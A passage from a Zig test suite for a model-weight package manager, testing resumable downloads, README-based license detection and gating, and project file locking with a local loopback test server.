            return res.stdout;
        }
    }.run;

    const proj_yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: txn-resume-proj
        \\  version: 0.1.0
        \\weights:
        \\  oq4e:
        \\    source: hf://org/oq4e@{s}
        \\    optional: true
        \\    files:
        \\      shard_a.safetensors: {s}
        \\      shard_b.safetensors: {s}
        \\      tokenizer.json:
        \\        source: hf://org/hint4l@{s}
        \\        sha256: {s}
        \\
    , .{ commit_main, shard_a_sha, shard_b_sha, commit_tok, tok_sha });
    defer a.free(proj_yaml);
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/quickpack.yaml", .data = proj_yaml });

    try fsopen.changeDirPath(a, proj_abs);
    var m = try manifest.Manifest.parseFromYaml(a, proj_yaml);
    defer m.deinit();
    var lf = manifest.Lockfile.init(a);
    defer lf.deinit();
    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };
    const inputs = try resolution.prepare(&m);

    // Baseline 0-weight transactional install.
    _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "metal", .{
        .allow_resolution = true,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = inputs,
        .home_env = home_env,
        .hf_api_base = base_url,
    });

    // Seed a stale partial from an older rev/pin of the SAME repo AND an unrelated other repo.
    const same_repo_tag = fetcher.computeHfRepoTag("org/oq4e", null);
    const stale_same_dir = try std.fmt.allocPrint(a, ".qpk-history/.partial/hf-{s}-00000000000000000000000000000000", .{same_repo_tag});
    defer a.free(stale_same_dir);
    try std.Io.Dir.cwd().createDirPath(io, stale_same_dir);
    const stale_same_file = try std.fmt.allocPrint(a, "{s}/old.part", .{stale_same_dir});
    defer a.free(stale_same_file);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = stale_same_file, .data = "old-rev-bytes" });

    const other_repo_dir = ".qpk-history/.partial/hf-ffffffffffffffff-11111111111111111111111111111111";
    try std.Io.Dir.cwd().createDirPath(io, other_repo_dir);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = other_repo_dir ++ "/abandoned.part", .data = "other-repo" });

    // Run 1 through `installTransactional` (`qpk install --weight oq4e`):
    // `shard_a` completes, `shard_b` drops TCP at 16384 bytes -> transaction fails & deletes its slot.
    var rw = try fetcher.resolveDeclaredWeightForInstall(a, io, &m, &lf, triple, "oq4e");
    defer rw.deinit(a);
    try std.testing.expectError(
        fetcher.FetchError.Exited,
        fetcher.installTransactional(a, io, &m, &lf, &.{}, "metal", .{
            .allow_resolution = true,
            .install_weight = rw.asSelected(),
            .preserve_section_build_mode = true,
            .target_triple = triple,
            .use_shared_store = true,
            .inputs_digest = inputs,
            .home_env = home_env,
            .hf_api_base = base_url,
        }),
    );

    // Allow completion & clear log, then Run 2 through `installTransactional`:
    // must re-fetch 0 bytes of `shard_a`, send `Range: bytes=16384-` for `shard_b`,
    // sweep `stale_same_dir` (same repo old rev), and keep `other_repo_dir` untouched until gc.
    const u_allow = try std.fmt.allocPrint(a, "{s}/__allow_complete__", .{base_url});
    defer a.free(u_allow);
    a.free(try httpGet(a, io, u_allow));

    _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "metal", .{
        .allow_resolution = true,
        .install_weight = rw.asSelected(),
        .preserve_section_build_mode = true,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = inputs,
        .home_env = home_env,
        .hf_api_base = base_url,
    });

    const u_log = try std.fmt.allocPrint(a, "{s}/__log__", .{base_url});
    defer a.free(u_log);
    const log_json = try httpGet(a, io, u_log);
    defer a.free(log_json);
    try std.testing.expect(std.mem.indexOf(u8, log_json, "shard_a.safetensors") == null);
    try std.testing.expect(std.mem.indexOf(u8, log_json, "\"range\": \"bytes=16384-\"") != null);
    try std.testing.expect(std.mem.indexOf(u8, log_json, "\"status\": 206") != null);

    // Installed files verified in live `.quickpack/weights/oq4e/`.
    const got_a = try fetcher.sha256File(a, ".quickpack/weights/oq4e/shard_a.safetensors");
    const got_b = try fetcher.sha256File(a, ".quickpack/weights/oq4e/shard_b.safetensors");
    const got_t = try fetcher.sha256File(a, ".quickpack/weights/oq4e/tokenizer.json");
    try std.testing.expectEqualStrings(&shard_a_sha, &got_a);
    try std.testing.expectEqualStrings(&shard_b_sha, &got_b);
    try std.testing.expectEqualStrings(&tok_sha, &got_t);

    // Stale partial for the same repo was swept on success; unrelated repo's partial remains for `gc`.
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, stale_same_file, .{}));
    _ = try std.Io.Dir.cwd().statFile(io, other_repo_dir ++ "/abandoned.part", .{});

    // `qpk gc` dry-run reports the abandoned partial without deleting it; real `gc` sweeps it.
    const dry_rep = try gc.collect(a, io, true, .{}, null);
    try std.testing.expectEqual(@as(usize, 1), dry_rep.partials_removed);
    _ = try std.Io.Dir.cwd().statFile(io, other_repo_dir ++ "/abandoned.part", .{});

    const gc_rep = try gc.collect(a, io, false, .{}, null);
    try std.testing.expectEqual(@as(usize, 1), gc_rep.partials_removed);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, other_repo_dir ++ "/abandoned.part", .{}));
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, ".qpk-history/.partial", .{}));
}

test "E2E Bug 1: HF README.md YAML frontmatter license detection, precedence, and fail-closed" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    // 1. Model card with `license: apache-2.0` in YAML frontmatter and NO `LICENSE` file.
    const hf_dir = try std.fmt.allocPrint(a, "{s}/.quickpack/weights/oq4e", .{root_abs});
    defer a.free(hf_dir);
    try std.Io.Dir.cwd().createDirPath(io, hf_dir);
    const hf_readme = try std.fmt.allocPrint(a, "{s}/README.md", .{hf_dir});
    defer a.free(hf_readme);
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = hf_readme,
        .data =
        \\---
        \\library_name: mlx
        \\license: apache-2.0
        \\base_model: Qwen/Qwen4-35B-A3B
        \\---
        \\
        \\# Model Card
        \\
        ,
    });

    var dir_h = try store_mod.Dir.openPath(a, hf_dir);
    defer dir_h.close();

    var rep = try license.checkPackageTree(a, &dir_h, null, .{
        .package_name = "oq4e",
        .is_dependency = true,
    });
    defer rep.deinit();
    try std.testing.expect(!rep.blocked);
    try std.testing.expectEqualStrings("Apache-2.0", rep.primary_license orelse "");
    try std.testing.expect(rep.primary_from_readme);
    try std.testing.expectEqual(license.LicenseCategory.permissive, rep.primary_category);
    try std.testing.expect(rep.requires_attribution);

    var decl = try license.declaredLicense(a, &dir_h);
    defer decl.deinit();
    try std.testing.expectEqualStrings("Apache-2.0", decl.primary orelse "");
    try std.testing.expect(decl.primary_from_readme);

    // Notices must clearly mark the license as `(from README.md)`.
    var opened_st = try store_mod.Store.open(a, root_abs, .live);
    defer opened_st.deinit(a);
    const st = &opened_st.ok;
    const entries = [_]license.NoticeEntryInput{.{
        .name = "oq4e",
        .kind = "weights",
        .source = "hf",
        .resolved = "hf://org/oq4e",
        .sha256 = manifest.TREE_DIGEST_PREFIX ++ "0000000000000000000000000000000000000000000000000000000000000000",
    }};
    const notices = try license.generateNotices(a, io, st, "demo", "0.1.0", &entries);
    defer a.free(notices);
    try std.testing.expect(std.mem.indexOf(u8, notices, "`Apache-2.0 (from README.md)`") != null);

    // Adapter synthesis must NOT launder a README.md frontmatter license into `package.license`,
    // otherwise `.quickpack-adapted.yaml` would mask `primary_from_readme` on installed weights.
    var adapted_hf = try adapter.detectAndSynthesize(a, io, hf_dir, "oq4e", .weight, null);
    defer adapted_hf.deinit(a);
    try std.testing.expect(adapted_hf.manifest.?.license == null);

    // 2. Explicit LICENSE file wins over README.md (`primary_from_readme == false`),
    //    and notices do NOT append `(from README.md)`.
    const both_dir = try std.fmt.allocPrint(a, "{s}/.quickpack/weights/both", .{root_abs});
    defer a.free(both_dir);
    try std.Io.Dir.cwd().createDirPath(io, both_dir);
    const both_readme = try std.fmt.allocPrint(a, "{s}/README.md", .{both_dir});
    defer a.free(both_readme);
    const both_lic = try std.fmt.allocPrint(a, "{s}/LICENSE", .{both_dir});
    defer a.free(both_lic);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = both_readme, .data = "---\nlicense: apache-2.0\n---\n# Card\n" });
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = both_lic,
        .data = "MIT License\n\nCopyright (c) 2026 Example\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software.\n",
    });
    var both_h = try store_mod.Dir.openPath(a, both_dir);
    defer both_h.close();
    var both_rep = try license.checkPackageTree(a, &both_h, null, .{ .package_name = "both", .is_dependency = true });
    defer both_rep.deinit();
    try std.testing.expect(!both_rep.blocked);
    try std.testing.expectEqualStrings("MIT", both_rep.primary_license orelse "");
    try std.testing.expect(!both_rep.primary_from_readme);

    var both_decl = try license.declaredLicense(a, &both_h);
    defer both_decl.deinit();
    try std.testing.expectEqualStrings("MIT", both_decl.primary orelse "");
    try std.testing.expect(!both_decl.primary_from_readme);

    // 3. Large (>64 KiB) root README.md must NOT fail with TextTooLarge/UnreadableRootLicense,
    //    AND must still scan SPDX headers after the 64 KiB prefix.
    const big_dir = try std.fmt.allocPrint(a, "{s}/.quickpack/weights/big", .{root_abs});
    defer a.free(big_dir);
    try std.Io.Dir.cwd().createDirPath(io, big_dir);
    const big_readme = try std.fmt.allocPrint(a, "{s}/README.md", .{big_dir});
    defer a.free(big_readme);
    {
        var big_buf: std.ArrayListUnmanaged(u8) = .empty;
        defer big_buf.deinit(a);
        try big_buf.appendSlice(a, "---\nlicense: mit\n---\n# Large Model Card\n");
        try big_buf.appendNTimes(a, 'x', license.README_FRONTMATTER_MAX_BYTES + 4096);
        try big_buf.appendSlice(a, "\n");
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = big_readme, .data = big_buf.items });
    }
    var big_h = try store_mod.Dir.openPath(a, big_dir);
    defer big_h.close();
    var big_rep = try license.checkPackageTree(a, &big_h, null, .{ .package_name = "big", .is_dependency = true });
    defer big_rep.deinit();
    try std.testing.expect(!big_rep.blocked);
    try std.testing.expectEqualStrings("MIT", big_rep.primary_license orelse "");
    try std.testing.expect(big_rep.primary_from_readme);
    var big_decl = try license.declaredLicense(a, &big_h);
    defer big_decl.deinit();
    try std.testing.expectEqualStrings("MIT", big_decl.primary orelse "");
    try std.testing.expect(big_decl.primary_from_readme);

    // 4. Fail-closed cases: copyleft, non-commercial, `other`, custom/unknown, multi-license list,
    //    duplicate key, unclosed frontmatter, and nested `docs/README.md` MUST all block!
    const blocked_cases = [_]struct { name: []const u8, body: []const u8, want_spdx: ?[]const u8 }{
        .{ .name = "gpl", .body = "---\nlicense: gpl-3.0\n---\n", .want_spdx = "GPL-3.0-only" },
        .{ .name = "nc", .body = "---\nlicense: cc-by-nc-4.0\n---\n", .want_spdx = "CC-BY-NC-4.0" },
        .{ .name = "other", .body = "---\nlicense: other\nlicense_name: qwen\n---\n", .want_spdx = "UNKNOWN" },
        .{ .name = "custom", .body = "---\nlicense: llama3\n---\n", .want_spdx = "llama3" },
        .{ .name = "list", .body = "---\nlicense:\n  - apache-2.0\n  - gpl-3.0\n---\n", .want_spdx = "UNKNOWN" },
        .{ .name = "dup", .body = "---\nlicense: apache-2.0\nlicense: gpl-3.0\n---\n", .want_spdx = "UNKNOWN" },
        .{ .name = "unclosed", .body = "---\nlicense: apache-2.0\n", .want_spdx = "MISSING" },
    };
    for (blocked_cases) |tc| {
        const cdir = try std.fmt.allocPrint(a, "{s}/blocked_{s}", .{ root_abs, tc.name });
        defer a.free(cdir);
        try std.Io.Dir.cwd().createDirPath(io, cdir);
        const crm = try std.fmt.allocPrint(a, "{s}/README.md", .{cdir});
        defer a.free(crm);
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = crm, .data = tc.body });
        var ch = try store_mod.Dir.openPath(a, cdir);
        defer ch.close();
        var crep = try license.checkPackageTree(a, &ch, null, .{ .package_name = tc.name, .is_dependency = true });
        defer crep.deinit();
        try std.testing.expect(crep.blocked);
        if (tc.want_spdx) |ws| {
            try std.testing.expectEqualStrings(ws, crep.block_spdx orelse "");
        }
    }

    // 5. Nested `docs/README.md` with frontmatter is NOT a root package license -> blocks as MISSING.
    const nested_dir = try std.fmt.allocPrint(a, "{s}/nested_rm", .{root_abs});
    defer a.free(nested_dir);
    const nested_docs = try std.fmt.allocPrint(a, "{s}/docs", .{nested_dir});
    defer a.free(nested_docs);
    try std.Io.Dir.cwd().createDirPath(io, nested_docs);
    const nested_rm = try std.fmt.allocPrint(a, "{s}/README.md", .{nested_docs});
    defer a.free(nested_rm);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = nested_rm, .data = "---\nlicense: apache-2.0\n---\n" });
    var nh = try store_mod.Dir.openPath(a, nested_dir);
    defer nh.close();
    var nrep = try license.checkPackageTree(a, &nh, null, .{ .package_name = "nested", .is_dependency = true });
    defer nrep.deinit();
    try std.testing.expect(nrep.blocked);
    try std.testing.expectEqualStrings("MISSING", nrep.block_spdx orelse "");

    // 6. Explicit MIT LICENSE + copyleft `license: gpl-3.0` in README.md MUST still block!
    const conflict_dir = try std.fmt.allocPrint(a, "{s}/conflict_rm", .{root_abs});
    defer a.free(conflict_dir);
    try std.Io.Dir.cwd().createDirPath(io, conflict_dir);
    const cf_lic = try std.fmt.allocPrint(a, "{s}/LICENSE", .{conflict_dir});
    defer a.free(cf_lic);
    const cf_rm = try std.fmt.allocPrint(a, "{s}/README.md", .{conflict_dir});
    defer a.free(cf_rm);
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = cf_lic,
        .data = "MIT License\n\nCopyright (c) 2026 Example\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software.\n",
    });
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = cf_rm, .data = "---\nlicense: gpl-3.0\n---\n" });
    var cfh = try store_mod.Dir.openPath(a, conflict_dir);
    defer cfh.close();
    var cfrep = try license.checkPackageTree(a, &cfh, null, .{ .package_name = "conflict", .is_dependency = true });
    defer cfrep.deinit();
    try std.testing.expect(cfrep.blocked);
    try std.testing.expectEqualStrings("GPL-3.0-only", cfrep.block_spdx orelse "");
}

test "E2E Bug 2: allowEmptyVerifiedSection permits a resolved lock without packages if the project's file is there" {
    try std.testing.expect(resolution_mod.allowEmptyVerifiedSection(true, true));
    try std.testing.expect(!resolution_mod.allowEmptyVerifiedSection(true, false));
    try std.testing.expect(!resolution_mod.allowEmptyVerifiedSection(false, true));
}

test "E2E Bug 4: publishLicenseGate skip_project_root applies only in report mode and still audits deps strictly" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    // Global container dir has NO LICENSE file (just `quickpack.yaml` with no `license:`).
    const qyaml_p = try std.fmt.allocPrint(a, "{s}/quickpack.yaml", .{root_abs});
    defer a.free(qyaml_p);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = qyaml_p, .data = "package:\n  name: global\n" });

    var proj_dir = try store_mod.Dir.openPath(a, root_abs);
    defer proj_dir.close();

    // 1. Report mode with `skip_project_root = true` and 0 deps -> unblocked (`skipped_project_root == true`).
    var g_ok = try publish_gate.publishLicenseGate(a, io, .{
        .project_name = "global",
        .project_version = null,
        .project_dir = &proj_dir,
        .store_opt = null,
        .entries = &.{},
        .policy = null,
        .mode = .report,
        .skip_project_root = true,
    });
    defer g_ok.deinit();
    try std.testing.expect(g_ok.skipped_project_root);
    try std.testing.expect(!g_ok.isBlocked());

    // 2. Publish mode MUST IGNORE `skip_project_root = true` and STILL block on missing root LICENSE!
    var g_pub = try publish_gate.publishLicenseGate(a, io, .{
        .project_name = "global",
        .project_version = null,
        .project_dir = &proj_dir,
        .store_opt = null,
        .entries = &.{},
        .policy = null,
        .mode = .publish,
        .skip_project_root = true,
    });
    defer g_pub.deinit();
    try std.testing.expect(!g_pub.skipped_project_root);
    try std.testing.expect(g_pub.isBlocked());
    try std.testing.expect(g_pub.project_report.blocked);
}

test "E2E Bug 5: HashMismatch preflight diagnostic names package and recovery commands" {
    const a = std.testing.allocator;
    const msg = try resolution_mod.formatHashMismatchDiagAlloc(a, "my-weights");
    defer a.free(msg);
    try std.testing.expect(std.mem.indexOf(u8, msg, "'my-weights'") != null);
    try std.testing.expect(std.mem.indexOf(u8, msg, "HashMismatch") != null);
    try std.testing.expect(std.mem.indexOf(u8, msg, "qpk verify") != null);
    try std.testing.expect(std.mem.indexOf(u8, msg, "qpk clean && qpk install --frozen") != null);
}

test "#1522: SIGKILLed parent leaves orphan curl holding project LOCK_EX until curl exits" {
    const a = std.testing.allocator;
    const io = std.testing.io;
    const tools = @import("tools.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    // Local loopback HTTP server that signals readiness once curl starts reading, then holds
    // the connection open until `/__release__` is requested.
    const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{root_abs});
    defer a.free(port_file);
    const connected_file = try std.fmt.allocPrint(a, "{s}/connected.txt", .{root_abs});
    defer a.free(connected_file);
    const srv_py = try std.fmt.allocPrint(a, "{s}/slow_srv.py", .{root_abs});
    defer a.free(srv_py);
    const py = try std.fmt.allocPrint(a,
        \\import http.server, os, sys, threading
        \\ev = threading.Event()
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, *a): pass
        \\    def do_GET(self):
        \\        if self.path == "/__release__":
        \\            ev.set()
        \\            self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"ok")
        \\        elif self.path == "/slow":
        \\            self.send_response(200); self.send_header("Content-Length", "10"); self.end_headers()
        \\            self.wfile.write(b"12345"); self.wfile.flush()
        \\            open(sys.argv[2], "w").write("1")
        \\            ev.wait(timeout=15)
        \\            try:
        \\                self.wfile.write(b"67890"); self.wfile.flush()
        \\            except OSError:
        \\                pass
        \\        else:
        \\            self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
        \\s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(s.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\s.serve_forever()
    , .{});
    defer a.free(py);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = srv_py, .data = py });

    var srv_child = try std.process.spawn(io, .{
        .argv = &.{ "python3", srv_py, port_file, connected_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer srv_child.kill(io);

    const port = try test_port.waitForPortFile(a, io, port_file);
    const dl_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}/slow", .{port});
    defer a.free(dl_url);
    const rel_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}/__release__", .{port});
    defer a.free(rel_url);
    const out_file = try std.fmt.allocPrint(a, "{s}/slow.part", .{root_abs});
    defer a.free(out_file);

    // Fork a child process simulating `qpk`: acquires LOCK_EX on `.qpk-history/.lock`
    // and launches `.hf_download` (`curl`) inheriting the lock fd.
    const c_proc = struct {
        extern "c" fn fork() std.c.pid_t;
        extern "c" fn _exit(status: c_int) noreturn;
    };
    const pid = c_proc.fork();
    if (pid == 0) {
        var root_d = fsopen.openDir(a, fsopen.CWD, root_abs, .{ .source = .typed, .max_bytes = 0 }) catch c_proc._exit(2);
        var lock = project_lock.acquireWrite(a, root_d.fd, project_lock.DEFAULT_HISTORY_REL, project_lock.DEFAULT_HISTORY_REL) catch c_proc._exit(3);
        _ = tools.runVoid(a, io, .hf_download, .{
            .url = dl_url,
            .out_path = out_file,
            .inherit_lock_fd = lock.fd,
            .env_lookup = .{},
        }) catch {};
        lock.release();
        root_d.close();
        c_proc._exit(0);
    }
    try std.testing.expect(pid > 0);

    // Wait until curl is actively streaming bytes from the server.
    var saw_connected = false;
    var tries: usize = 0;
    while (tries < 400) : (tries += 1) {
        if (std.Io.Dir.cwd().statFile(io, connected_file, .{})) |_| {
            saw_connected = true;
            break;
        } else |_| std.Io.sleep(io, .fromMilliseconds(25), .awake) catch {};
    }
    try std.testing.expect(saw_connected);

    // SIGKILL the simulated `qpk` parent while `curl` is mid-download, and reap it!
    _ = std.c.kill(pid, std.c.SIG.KILL);
    var status: c_int = 0;
    while (std.c.waitpid(pid, &status, 0) < 0) {}

    // Even though the `qpk` parent is dead and reaped, the orphan `curl` MUST still hold LOCK_EX!
    const hist_path = try std.fmt.allocPrint(a, "{s}/.qpk-history", .{root_abs});
    defer a.free(hist_path);
    var hdir = try fsopen.openDir(a, fsopen.CWD, hist_path, .{ .source = .typed, .max_bytes = 0 });
    defer hdir.close();
    const probe_fd = (try fsopen.openLockFileAt(a, hdir.fd, project_lock.LOCK_FILE_NAME, false)).?;
    defer _ = std.c.close(probe_fd);
    try std.testing.expect(!(try fsopen.flockTry(probe_fd, true)));

    // Release the HTTP stream so the orphan `curl` finishes and exits; LOCK_EX must then become free!
    var rel_res = try tools.run(a, io, .hf_api, .{ .url = rel_url, .env_lookup = .{} });
    rel_res.deinit(a);
    var unlocked = false;
    tries = 0;
    while (tries < 200) : (tries += 1) {
        if (try fsopen.flockTry(probe_fd, true)) {
            unlocked = true;
            break;
        }
        std.Io.sleep(io, .fromMilliseconds(25), .awake) catch {};
    }
    try std.testing.expect(unlocked);
}

test "#1522: mid-read lock creation retries unlocked openRead and lookup under LOCK_SH (ok and error)" {
    const lookup = @import("lookup.zig");
    const a = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();

    const HookState = struct {
        alloc: std.mem.Allocator,
        io: std.Io,
        root_fd: fsopen.Fd,
        yaml_path: ?[]const u8 = null,
        yaml_v2: ?[]const u8 = null,
        lock_path: []const u8,
        lock_v2: []const u8,
        fired: usize = 0,

        fn onAfterUnlockedRead(raw: ?*anyopaque) void {
            const self: *@This() = @ptrCast(@alignCast(raw.?));
            self.fired += 1;
            var wlock = project_lock.acquireWrite(
                self.alloc,
                self.root_fd,
                project_lock.DEFAULT_HISTORY_REL,
                project_lock.DEFAULT_HISTORY_REL,
            ) catch unreachable;
            defer wlock.release();
            if (self.yaml_path) |yp| {
                std.Io.Dir.cwd().writeFile(self.io, .{ .sub_path = yp, .data = self.yaml_v2.? }) catch unreachable;
            }
            std.Io.Dir.cwd().writeFile(self.io, .{ .sub_path = self.lock_path, .data = self.lock_v2 }) catch unreachable;
        }
    };

    const lock_v1 =
        \\version: 5
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    build_mode: build
        \\    resolution: null
        \\    provided_backends:
        \\      - metal
        \\    packages: {}
        \\
    ;
    const lock_v2 =
        \\version: 5
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    build_mode: build
        \\    resolution: null
        \\    provided_backends:
        \\      - cuda
        \\      - metal
        \\    packages: {}
        \\
    ;

    // Case A: `activation.Generation.openRead` starts unlocked (no `.qpk-history/.lock`),
    // a first writer creates `.lock` and updates `quickpack.yaml` + `quickpack.lock` mid-read;
    // `openRead` must retry under LOCK_SH and return the post-change bytes while holding LOCK_SH.
    {
        var tmp = std.testing.tmpDir(.{});
        defer tmp.cleanup();
        const root_rel = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
        defer a.free(root_rel);
        const yaml_p = try std.fmt.allocPrint(a, "{s}/quickpack.yaml", .{root_rel});
        defer a.free(yaml_p);
        const lock_p = try std.fmt.allocPrint(a, "{s}/quickpack.lock", .{root_rel});
        defer a.free(lock_p);
        try tmp.dir.createDirPath(io, ".quickpack");
        try cwd.writeFile(io, .{ .sub_path = yaml_p, .data = "package:\n  name: v1\n" });
        try cwd.writeFile(io, .{ .sub_path = lock_p, .data = lock_v1 });

        var root_dir = try fsopen.openDir(a, fsopen.CWD, root_rel, .{ .source = .project, .max_bytes = 0 });
        defer root_dir.close();

        var hstate = HookState{
            .alloc = a,
            .io = io,
            .root_fd = root_dir.fd,
            .yaml_path = yaml_p,
            .yaml_v2 = "package:\n  name: v2\n",
            .lock_path = lock_p,
            .lock_v2 = lock_v2,
        };
        project_lock.test_after_unlocked_read_ctx = &hstate;
        project_lock.test_after_unlocked_read_hook = HookState.onAfterUnlockedRead;
        defer {
            project_lock.test_after_unlocked_read_hook = null;
            project_lock.test_after_unlocked_read_ctx = null;
        }

        const cfg = activation.JournalConfig{
            .anchor_fd = root_dir.fd,
            .anchor_path = root_rel,
            .history_rel = project_lock.DEFAULT_HISTORY_REL,
            .live_rel = ".quickpack",
            .marker_name = ".qpk-lock",
            .external_target = "quickpack.lock",
            .manifest_target = "quickpack.yaml",
            .verify_fn = struct {
                fn v(_: std.mem.Allocator, _: std.Io, _: []const u8, _: []const u8) anyerror!void {}
            }.v,
        };
        var gen = try activation.Generation.openRead(a, io, cfg);
        defer gen.deinit();

        try std.testing.expectEqual(@as(usize, 1), hstate.fired);
        try std.testing.expect(gen.lockFd() != null);
        try std.testing.expectEqualStrings("package:\n  name: v2\n", (try gen.manifest()).?);
        try std.testing.expectEqualStrings(lock_v2, (try gen.lock()).?);
    }

    const yaml_two_backends = "package:\n  name: v2\nentrypoints:\n  cuda: {library: l.so}\n  metal: {library: l.dylib}\n";

    // Case B: `lookup.projectBackends` starts unlocked (ok result on attempt 0),
    // writer creates `.lock` and publishes both files mid-read -> must retry and return `["cuda", "metal"]`.
    {
        var tmp = std.testing.tmpDir(.{});
        defer tmp.cleanup();
        const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
        defer a.free(root_abs);
        const lock_p = try std.fmt.allocPrint(a, "{s}/quickpack.lock", .{root_abs});
        defer a.free(lock_p);
        try cwd.writeFile(io, .{ .sub_path = lock_p, .data = lock_v1 });
        const yaml_p = try std.fmt.allocPrint(a, "{s}/quickpack.yaml", .{root_abs});
        defer a.free(yaml_p);
        try cwd.writeFile(io, .{ .sub_path = yaml_p, .data = "package:\n  name: v1\nentrypoints:\n  metal: {library: l.dylib}\n" });

        var root_dir = try fsopen.openDir(a, fsopen.CWD, root_abs, .{ .source = .typed, .max_bytes = 0 });
        defer root_dir.close();

        var hstate = HookState{
            .alloc = a,
            .io = io,
            .root_fd = root_dir.fd,
            .yaml_path = yaml_p,
            .yaml_v2 = yaml_two_backends,
            .lock_path = lock_p,
            .lock_v2 = lock_v2,
        };
        project_lock.test_after_unlocked_read_ctx = &hstate;
        project_lock.test_after_unlocked_read_hook = HookState.onAfterUnlockedRead;
        defer {
            project_lock.test_after_unlocked_read_hook = null;
            project_lock.test_after_unlocked_read_ctx = null;
        }

        const backends = try lookup.projectBackends(a, io, root_abs);
        defer lookup.freeStringSlice(a, backends);
        try std.testing.expectEqual(@as(usize, 1), hstate.fired);
        try std.testing.expectEqual(@as(usize, 2), backends.len);
        try std.testing.expectEqualStrings("cuda", backends[0]);
        try std.testing.expectEqualStrings("metal", backends[1]);
    }

    // Case C: `lookup.projectBackends` starts unlocked on a torn project (no `quickpack.lock` yet,
    // so attempt 0 returns `error.LockfileMissing`), writer creates `.lock` and publishes `lock_v2` mid-read
    // -> error path must ALSO re-check `lockAppeared` and retry under LOCK_SH, returning `["cuda", "metal"]`.
    {
        var tmp = std.testing.tmpDir(.{});
        defer tmp.cleanup();
        const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
        defer a.free(root_abs);
        const lock_p = try std.fmt.allocPrint(a, "{s}/quickpack.lock", .{root_abs});
        defer a.free(lock_p);
        const yaml_p = try std.fmt.allocPrint(a, "{s}/quickpack.yaml", .{root_abs});
        defer a.free(yaml_p);

        var root_dir = try fsopen.openDir(a, fsopen.CWD, root_abs, .{ .source = .typed, .max_bytes = 0 });
        defer root_dir.close();

        var hstate = HookState{
            .alloc = a,
            .io = io,
            .root_fd = root_dir.fd,
            .yaml_path = yaml_p,
            .yaml_v2 = yaml_two_backends,
            .lock_path = lock_p,
            .lock_v2 = lock_v2,
        };
        project_lock.test_after_unlocked_read_ctx = &hstate;
        project_lock.test_after_unlocked_read_hook = HookState.onAfterUnlockedRead;
        defer {
            project_lock.test_after_unlocked_read_hook = null;
            project_lock.test_after_unlocked_read_ctx = null;
        }

        const backends = try lookup.projectBackends(a, io, root_abs);
        defer lookup.freeStringSlice(a, backends);
        try std.testing.expectEqual(@as(usize, 1), hstate.fired);
        try std.testing.expectEqual(@as(usize, 2), backends.len);
        try std.testing.expectEqualStrings("cuda", backends[0]);
        try std.testing.expectEqualStrings("metal", backends[1]);
    }
}

test "#1523 item 2: preserve .part on transient/503 error during resume, reset only on HTTP 416" {
    const tools = @import("tools.zig");
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(root_abs);

    const commit_main = "1111111111111111111111111111111111111111";
    const payload = try a.alloc(u8, 65536);
    defer a.free(payload);
    for (payload, 0..) |*b, idx| b.* = @truncate((idx * 31 + 7) & 0xff);
    var raw_sha: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(payload, &raw_sha, .{});
    const payload_sha = std.fmt.bytesToHex(raw_sha, .lower);

    const payload_file = try std.fmt.allocPrint(a, "{s}/payload.bin", .{root_abs});
    defer a.free(payload_file);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = payload_file, .data = payload });

